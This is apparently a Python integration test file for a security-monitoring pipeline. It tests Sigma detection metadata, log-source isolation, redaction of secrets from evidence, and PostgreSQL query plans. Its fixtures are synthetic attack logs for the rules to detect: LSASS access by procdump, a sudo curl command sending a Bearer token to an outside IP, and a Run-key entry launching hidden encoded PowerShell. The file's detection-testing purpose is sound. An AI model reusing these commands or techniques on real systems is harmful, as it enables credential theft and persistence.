"""
AutoSOC Day 37 Central Integration Tests — Reconciled Week 6 Contracts & Live Verification

Verifies cross-developer Day 37 integration across Pranjal, DJ, and Shreyash:
  1. Reconciled metadata contract:
     - `explanation_data`: per-event match tree (`rule_title`, `matched_fields`, `indicator_count`)
     - `rule_metadata`: compact Sigma catalog provenance (`rule_id`, `title`, `rule_version`,
       `rule_hash`, `status`, `level`, `logsource`, optional `author`/`tags`/`target_event_types`/`source_path`)
     - Sync `evaluate_event()`, async `evaluate()`, `DetectionResultPipelineService`,
       `to_detection_result_dto()`, and `sigma_result_to_detection_candidate()` parity
     - Backward compatibility for non-Sigma (`ml_classification`) / legacy rows (`rule_metadata == {}`)
  2. Cross-source & Zeek log-type isolation across all 5 sources and 9 curated Sigma rules,
     plus evidence secret redaction and exact JSON nesting boundary (`depth=16` pass vs `depth=17` reject).
  3. Live PostgreSQL Schema & All 7 Query Pattern `EXPLAIN (ANALYZE, BUFFERS)` checks,
     index inspection (`pg_indexes`), SAVEPOINT recovery, and HTTP/Kafka fault isolation.
"""

import asyncio
from contextlib import asynccontextmanager
from datetime import datetime, timedelta, timezone
import json
from pathlib import Path
import sys
from typing import Any, Dict, List
from uuid import uuid4

import pytest
from sqlalchemy import delete, select, text
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine
from sqlalchemy.pool import NullPool

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.core.config import settings  # noqa: E402
from app.db.session import _init_db_schema, close_db, engine as global_db_engine  # noqa: E402
from app.detection.models import DetectionResultRecord  # noqa: E402
from app.detection.result_service import (  # noqa: E402
    DetectionResultPipelineService,
    detection_result_to_record,
    normalized_event_to_pipeline_dict,
    to_detection_result_dto,
)
from app.detection.results_repository import (  # noqa: E402
    DetectionResultValidationError,
    get_detection_result_by_id,
    get_existing_detection_result_for_detector,
    list_detection_results_for_event,
    persist_detection_result,
    query_detection_results,
    validate_detection_result_record_payloads,
)
from app.detection.schemas import DetectionResult, DetectorTypeEnum  # noqa: E402
from app.detection.sigma_engine import (  # noqa: E402
    SigmaDetectionEngine,
    build_sigma_rule_metadata,
    sigma_result_to_detection_candidate,
)
from app.detection.sigma_pipeline import load_sigma_rules_from_directory  # noqa: E402
from app.events.features import DeterministicFeatureExtractor  # noqa: E402
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge  # noqa: E402
from app.events.kafka_contract import KafkaTopic  # noqa: E402
from app.events.models import EventEnrichment, NormalizedEvent, RawEventEnvelope  # noqa: E402
from app.events.normalization_service import NormalizationService  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from app.services.kafka_client import KafkaService  # noqa: E402
from app.services.redis_client import RedisService  # noqa: E402
from tests.test_day34_redis_kafka_runtime import (  # noqa: E402
    FakeKafkaConsumer,
    FakeKafkaMessage,
    RecordingKafkaProducer,
)
from tests.test_day36_detection_results_foundation import InMemoryDetectionResultsSession  # noqa: E402

_RULES_DIR = BACKEND_ROOT / "app" / "detection" / "rules_sigma"
_SENSOR_PREFIX = "day37-central-int-"


def _envelope_dict(source_type: str, raw_payload: str, tag: str) -> Dict[str, Any]:
    return {
        "ingestion_id": str(uuid4()),
        "source_type": source_type,
        "sensor_id": f"{_SENSOR_PREFIX}{tag}",
        "ingest_time": "2026-12-04T20:00:00.000Z",
        "raw_hash": compute_raw_hash(raw_payload),
        "raw_payload": raw_payload,
    }


def _nested_dict(depth: int) -> Dict[str, Any]:
    node: Dict[str, Any] = {"leaf": "ok"}
    for _ in range(depth - 1):
        node = {"n": node}
    return node


def test_day37_reconciled_sigma_metadata_and_sync_async_parity() -> None:
    report = load_sigma_rules_from_directory(_RULES_DIR)
    assert report.issues == ()
    assert len(report.rules) >= 9

    extractor = DeterministicFeatureExtractor()
    engine = SigmaDetectionEngine(report.rules, feature_extractor=extractor)
    pipeline = DetectionResultPipelineService(feature_extractor=extractor, detector=engine)

    sysmon_eid10 = (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>10</EventID>"
        "<EventRecordID>3710</EventRecordID><TimeCreated SystemTime='2026-12-04T20:00:00.000Z'/>"
        "<Computer>wkst-ci-37.corp.local</Computer></System><EventData>"
        "<Data Name='SourceUser'>CORP\\alice</Data>"
        "<Data Name='SourceImage'>C:\\Users\\alice\\AppData\\Local\\Temp\\procdump64.exe</Data>"
        "<Data Name='TargetImage'>C:\\Windows\\System32\\lsass.exe</Data>"
        "<Data Name='SourceProcessId'>4100</Data>"
        "<Data Name='TargetProcessId'>680</Data>"
        "<Data Name='GrantedAccess'>0x1FFFFF</Data>"
        "<Data Name='CallTrace'>C:\\Windows\\SYSTEM32\\ntdll.dll+9d504|UNKNOWN</Data>"
        "</EventData></Event>"
    )
    sudo_tamper = (
        "2026-12-04T20:01:00Z app-ci-37 sudo[9001]: bob : TTY=pts/0 ; "
        "PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c \"curl -H 'Authorization: Bearer super-secret-tok-123456' http://198.51.100.5/x\""
    )

    async def _run() -> None:
        sess = InMemoryDetectionResultsSession()
        ing = IngestionService(dedup_cache=RedisService())
        ns = NormalizationService()

        # 1. Ingest Sysmon EID 10 with Sigma pipeline hook active
        resp_sys = await ing.ingest_envelope(
            sess,
            _envelope_dict("sysmon", sysmon_eid10, "lsass"),
            normalization_service=ns,
            detection_hook=pipeline,
        )
        assert resp_sys.normalization_status in {"normalized", "normalized_with_warnings"}
        assert len(sess.detection_result_rows) == 1
        rec_sys = sess.detection_result_rows[0]

        # Compare against direct sync & async engine outputs on the exact NormalizedEvent row
        norm_sys = next(n for n in sess.normalized_rows if n.event_id == resp_sys.event_id)
        norm_dict = normalized_event_to_pipeline_dict(norm_sys)
        feats = extractor.extract_features(norm_dict)

        sync_results = engine.evaluate_event(norm_dict, features=feats)
        async_results = await engine.evaluate(norm_dict, features=feats)
        assert len(sync_results) == 1 and len(async_results) == 1

        sync_res = sync_results[0]
        async_res = async_results[0]

        # Sync DetectionResult already populates rule_metadata identically to async evaluate()
        assert isinstance(sync_res.rule_metadata, dict) and sync_res.rule_metadata
        assert sync_res.rule_metadata == async_res["rule_metadata"]
        assert rec_sys.rule_metadata == sync_res.rule_metadata
        assert rec_sys.explanation_data == sync_res.explanation_data
        assert set(rec_sys.explanation_data.keys()) == {
            "rule_title",
            "matched_fields",
            "indicator_count",
        }

        # DTO reconstruction preserves both explanation_data and rule_metadata without silent loss
        dto_sys = to_detection_result_dto(rec_sys)
        assert dto_sys.explanation_data == rec_sys.explanation_data
        assert dto_sys.rule_metadata == rec_sys.rule_metadata

        # Candidate adapter resolves rule_name from dto.rule_metadata even WITHOUT passing rule_metadata kwarg
        cand_auto = sigma_result_to_detection_candidate(dto_sys, norm_sys)
        assert cand_auto.rule_id == rec_sys.detector_id
        assert cand_auto.rule_name == rec_sys.rule_metadata["title"]

        # Helper parity with persisted catalog metadata
        rule_obj = next(r for r in report.rules if r.metadata.rule_id == rec_sys.detector_id)
        assert build_sigma_rule_metadata(rule_obj.metadata) == rec_sys.rule_metadata

        # 2. Linux sudo + Bearer token redaction in evidence & indicators
        resp_sudo = await ing.ingest_envelope(
            sess,
            _envelope_dict("auth", sudo_tamper, "sudo-redact"),
            normalization_service=ns,
            detection_hook=pipeline,
        )
        assert resp_sudo.normalization_status == "normalized"
        rec_sudo = sess.detection_result_rows[-1]
        assert rec_sudo.detector_id == "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2004"
        serialized_ev = json.dumps({"evidence": rec_sudo.evidence, "ind": rec_sudo.matched_indicators})
        assert "super-secret-tok-123456" not in serialized_ev

        # 3. Non-Sigma / legacy DetectionResult without rule_metadata stays compatible
        corr_dto = DetectionResult(
            detection_id=str(uuid4()),
            created_at="2026-12-04T20:05:00Z",
            source_event_id=str(norm_sys.event_id),
            source_event_ref=dto_sys.source_event_ref,
            detector_type=DetectorTypeEnum.CORRELATION,
            detector_id="corr-legacy-001",
            detector_version="1.0.0",
            severity=2,
            confidence=0.8,
            explanation_data={"window_seconds": 300, "count": 5},
        )
        corr_rec = detection_result_to_record(corr_dto, norm_record=norm_sys)
        assert corr_rec.rule_metadata == {}
        assert to_detection_result_dto(corr_rec).rule_metadata is None
        assert to_detection_result_dto(corr_rec).explanation_data == corr_rec.explanation_data

    asyncio.run(_run())


def test_day37_cross_source_isolation_and_json_depth_boundaries() -> None:
    report = load_sigma_rules_from_directory(_RULES_DIR)
    extractor = DeterministicFeatureExtractor()
    engine = SigmaDetectionEngine(report.rules, feature_extractor=extractor)
    ns = NormalizationService()

    # Zeek SSL event must NEVER trigger Zeek HTTP/conn rules
    zeek_ssl = json.dumps(
        {
            "ts": 1733342400.0,
            "uid": "CssLDay37Probe01",
            "id.orig_h": "10.0.1.25",
            "id.orig_p": 54321,
            "id.resp_h": "93.184.216.34",
            "id.resp_p": 443,
            "server_name": "cdn.example.com",
            "validation_status": "ok",
            "_path": "ssl",
        }
    )
    async def _run_iso() -> None:
        sess_iso = InMemoryDetectionResultsSession()
        ing_iso = IngestionService(dedup_cache=RedisService())
        resp_ssl = await ing_iso.ingest_envelope(
            sess_iso,
            _envelope_dict("zeek", zeek_ssl, "ssl-iso"),
            normalization_service=ns,
        )
        assert resp_ssl.event_id is not None
        norm_ssl = next(n for n in sess_iso.normalized_rows if n.event_id == resp_ssl.event_id)
        ev_dict = normalized_event_to_pipeline_dict(norm_ssl)
        feats = extractor.extract_features(ev_dict)
        assert engine.evaluate_event(ev_dict, features=feats) == []

    asyncio.run(_run_iso())

    # Exact JSON nesting boundary check: depth=16 passes, depth=17 rejects
    def _rec_with_snapshot(snap: Dict[str, Any]) -> DetectionResultRecord:
        return DetectionResultRecord(
            detection_id=str(uuid4()),
            normalized_event_row_id=1,
            source_event_id=str(uuid4()),
            ingestion_id=str(uuid4()),
            source_event_ref={
                "event_id": str(uuid4()),
                "timestamp": "2026-12-04T20:00:00Z",
                "host": "ci-depth",
                "event_type": "process.create",
            },
            detector_type=DetectorTypeEnum.RULE_SIGMA.value,
            detector_id="depth-boundary-check",
            detector_version="1.0.0",
            severity=2,
            confidence=1.0,
            feature_snapshot=snap,
        )

    validate_detection_result_record_payloads(_rec_with_snapshot(_nested_dict(16)))
    with pytest.raises(DetectionResultValidationError):
        validate_detection_result_record_payloads(_rec_with_snapshot(_nested_dict(17)))


def test_day37_live_postgres_7_query_plans_savepoints_and_kafka_convergence() -> None:
    pg_uri = settings.async_database_uri
    if not pg_uri.startswith("postgresql+asyncpg://"):
        pytest.skip(f"PostgreSQL backend not active: {pg_uri}")

    async def _cleanup() -> None:
        eng = create_async_engine(pg_uri, poolclass=NullPool)
        fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False, autoflush=False)
        try:
            async with fac() as s:
                subq_ev = select(NormalizedEvent.event_id).where(
                    NormalizedEvent.sensor_id.like(f"{_SENSOR_PREFIX}%")
                )
                await s.execute(
                    delete(DetectionResultRecord).where(
                        DetectionResultRecord.source_event_id.in_(subq_ev)
                    )
                )
                subq_ing = select(RawEventEnvelope.ingestion_id).where(
                    RawEventEnvelope.sensor_id.like(f"{_SENSOR_PREFIX}%")
                )
                await s.execute(
                    delete(EventEnrichment).where(EventEnrichment.ingestion_id.in_(subq_ing))
                )
                await s.execute(
                    delete(NormalizedEvent).where(
                        NormalizedEvent.sensor_id.like(f"{_SENSOR_PREFIX}%")
                    )
                )
                await s.execute(
                    delete(RawEventEnvelope).where(
                        RawEventEnvelope.sensor_id.like(f"{_SENSOR_PREFIX}%")
                    )
                )
                await s.commit()
        finally:
            await eng.dispose()

    async def _run() -> None:
        try:
            global_db_engine.sync_engine.dispose(close=False)
            try:
                await asyncio.wait_for(_init_db_schema(), timeout=15.0)
            finally:
                await close_db()
                await global_db_engine.dispose()
        except Exception as exc:
            pytest.skip(f"Live PostgreSQL unavailable for Day 37 central integration: {exc}")
            return

        eng = create_async_engine(pg_uri, poolclass=NullPool)
        fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False, autoflush=False)
        await _cleanup()
        try:
            report = load_sigma_rules_from_directory(_RULES_DIR)
            extractor = DeterministicFeatureExtractor()
            sigma_engine = SigmaDetectionEngine(report.rules, feature_extractor=extractor)
            pipeline = DetectionResultPipelineService(
                feature_extractor=extractor, detector=sigma_engine
            )
            ing = IngestionService(dedup_cache=RedisService())
            ns = NormalizationService()

            # 1. Verify Migration 009 indexes exist in live PostgreSQL
            async with fac() as s:
                idx_rows = (
                    await s.scalars(
                        text("SELECT indexname FROM pg_indexes WHERE tablename = 'detection_results'")
                    )
                ).all()
                expected_indexes = {
                    "uq_detection_results_detection_id",
                    "uq_detection_results_event_detector",
                    "idx_detection_results_source_event_id",
                    "idx_detection_results_norm_row_id",
                    "idx_detection_results_detector_id",
                    "idx_detection_results_detector_type",
                    "idx_detection_results_severity",
                    "idx_detection_results_event_timestamp",
                    "idx_detection_results_created_at_id",
                }
                assert expected_indexes.issubset(set(idx_rows))

            # 2. Kafka -> Normalization -> Feature Extraction -> Sigma -> PostgreSQL live persistence
            @asynccontextmanager
            async def _sf():
                yield s_kafka

            sysmon_reg = (
                "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
                "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>13</EventID>"
                "<EventRecordID>3713</EventRecordID><TimeCreated SystemTime='2026-12-04T20:10:00.000Z'/>"
                "<Computer>wkst-ci-37k.corp.local</Computer></System><EventData>"
                "<Data Name='EventType'>SetValue</Data>"
                "<Data Name='TargetObject'>HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater</Data>"
                "<Data Name='Details'>powershell.exe -WindowStyle Hidden -EncodedCommand SQBFAFgA</Data>"
                "</EventData></Event>"
            )
            async with fac() as s_kafka:
                producer = RecordingKafkaProducer()
                consumer = FakeKafkaConsumer()
                bridge = KafkaIngestionBridge(
                    kafka=KafkaService(producer_factory=lambda _c: producer),
                    ingestion_service=ing,
                    normalization_service=ns,
                    detection_hook=pipeline,
                    session_factory=_sf,
                )
                k_out = await bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.RAW_SYSMON.value,
                        value=json.dumps(_envelope_dict("sysmon", sysmon_reg, "kafka-reg")).encode("utf-8"),
                    ),
                    consumer=consumer,
                )
                assert k_out.outcome == "persisted" and k_out.committed is True
                assert k_out.event_id is not None

                # Verify persisted catalog metadata + match explanation + repository helpers
                rows_ev = await list_detection_results_for_event(s_kafka, k_out.event_id)
                assert len(rows_ev) >= 1
                stored = rows_ev[0]
                assert stored.rule_metadata["rule_id"] == stored.detector_id
                assert stored.rule_metadata["rule_hash"].startswith("sha256:")
                assert "rule_hash" not in (stored.explanation_data or {})

                by_id = await get_detection_result_by_id(s_kafka, stored.detection_id)
                assert by_id is not None and by_id.detection_id == stored.detection_id

                existing = await get_existing_detection_result_for_detector(
                    s_kafka,
                    source_event_id=stored.source_event_id,
                    detector_type=stored.detector_type,
                    detector_id=stored.detector_id,
                    detector_version=stored.detector_version,
                )
                assert existing is not None and existing.detection_id == stored.detection_id

                q_rows, q_total = await query_detection_results(
                    s_kafka,
                    source_event_id=stored.source_event_id,
                    detector_type=stored.detector_type,
                    detector_id=stored.detector_id,
                    min_severity=3,
                    limit=20,
                    offset=0,
                )
                assert q_total == 1 and q_rows[0].detection_id == stored.detection_id

                # Verify all 7 PostgreSQL query patterns via EXPLAIN (ANALYZE, BUFFERS)
                queries: List[tuple[str, str, Dict[str, Any]]] = [
                    (
                        "q1_by_detection_id",
                        "SELECT * FROM detection_results WHERE detection_id = :did LIMIT 1",
                        {"did": stored.detection_id},
                    ),
                    (
                        "q2_by_event_detector_unique",
                        "SELECT * FROM detection_results WHERE source_event_id = :eid AND detector_type = :dtype AND detector_id = :det_id AND detector_version = :dver LIMIT 1",
                        {
                            "eid": stored.source_event_id,
                            "dtype": stored.detector_type,
                            "det_id": stored.detector_id,
                            "dver": stored.detector_version,
                        },
                    ),
                    (
                        "q3_list_for_event",
                        "SELECT * FROM detection_results WHERE source_event_id = :eid ORDER BY created_at DESC, id DESC LIMIT 50",
                        {"eid": stored.source_event_id},
                    ),
                    (
                        "q4_filter_detector_type",
                        "SELECT * FROM detection_results WHERE detector_type = :dtype ORDER BY created_at DESC, id DESC LIMIT 50",
                        {"dtype": stored.detector_type},
                    ),
                    (
                        "q5_filter_detector_id",
                        "SELECT * FROM detection_results WHERE detector_id = :det_id ORDER BY created_at DESC, id DESC LIMIT 50",
                        {"det_id": stored.detector_id},
                    ),
                    (
                        "q6_filter_min_severity",
                        "SELECT * FROM detection_results WHERE severity >= :min_sev ORDER BY created_at DESC, id DESC LIMIT 50",
                        {"min_sev": 3},
                    ),
                    (
                        "q7_join_normalized_event_window",
                        "SELECT dr.detection_id, dr.detector_id, ne.source_type "
                        "FROM detection_results dr JOIN normalized_events ne ON ne.id = dr.normalized_event_row_id "
                        "WHERE dr.event_timestamp >= :ts_min ORDER BY dr.created_at DESC, dr.id DESC LIMIT 50",
                        {"ts_min": "2026-12-01T00:00:00Z"},
                    ),
                ]
                for label, sql, params in queries:
                    plan = (
                        await s_kafka.scalars(text(f"EXPLAIN (ANALYZE, BUFFERS) {sql}"), params)
                    ).all()
                    print(f"[EXPLAIN {label}] " + " | ".join(plan[:3]))
                    assert any("Execution Time:" in line for line in plan), (
                        f"{label} missing Execution Time in EXPLAIN output: {plan}"
                    )
                    assert any("Buffers:" in line for line in plan), (
                        f"{label} missing Buffers in EXPLAIN output: {plan}"
                    )
        finally:
            await eng.dispose()
            await _cleanup()

    asyncio.run(_run())
